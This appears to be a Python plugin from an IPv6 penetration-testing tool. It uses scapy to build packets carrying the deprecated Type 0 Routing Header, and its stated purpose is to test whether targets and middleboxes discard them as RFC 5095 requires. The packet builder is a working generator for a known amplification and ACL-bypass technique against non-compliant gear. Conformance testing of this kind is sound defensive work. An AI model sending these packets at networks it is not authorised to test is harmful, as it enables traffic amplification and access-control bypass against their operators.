"""Type 0 Routing Header (RH0) source routing (survey 2.6).

Root cause: RH0 let a packet carry a list of intermediate addresses the packet must be
routed through, each node decrementing Segments Left and forwarding to the next. Two on-
path hosts could bounce a packet between themselves many times (RFC 5095 traffic
amplification / ACL bypass), so RH0 was deprecated: a conformant node MUST discard an
RH0 with Segments Left != 0. This module emits such a packet so you can confirm a target
or middlebox actually enforces that - on non-compliant gear it still amplifies.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6, IPv6ExtHdrRouting

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class RoutingHeader0(AttackPlugin):
    id = "exthdr-rh0"
    name = "Type 0 Routing Header (deprecated source routing)"
    category = "exthdr"
    aliases = ("rh0", "routing-header")
    description = (
        "Send a packet carrying a deprecated RH0 with waypoints and Segments Left > 0 "
        "(RFC 5095) to test whether a target/middlebox discards it as required."
    )
    survey_ref = "2.6"
    rfc_refs = ("RFC 5095", "RFC 8200 Sec 4.4")
    efficacy = (
        "A conformance test: only a host or middlebox that still processes deprecated RH0 "
        "forwards it (RFC 5095 requires discard); modern stacks drop it, so a drop is the "
        "expected pass."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("waypoints", "comma-separated waypoint addresses for the RH0 list",
                         default="2001:db8::2,2001:db8::3"),
            PluginOption("segleft", "Segments Left (default = number of waypoints)",
                         default=None, type=int),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        dst = ctx.target_host("2001:db8::1")
        waypoints = [w.strip() for w in ctx.opt("waypoints", "").split(",") if w.strip()]
        segleft = ctx.opt("segleft")
        segleft = int(segleft) if segleft is not None else len(waypoints)

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=dst)
                / IPv6ExtHdrRouting(type=0, segleft=segleft, addresses=waypoints)
                / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Ensure all hosts and routers discard RH0 with Segments Left != 0 (RFC 5095); "
            "most modern stacks do by default. Drop source-routed IPv6 at the perimeter."
        )
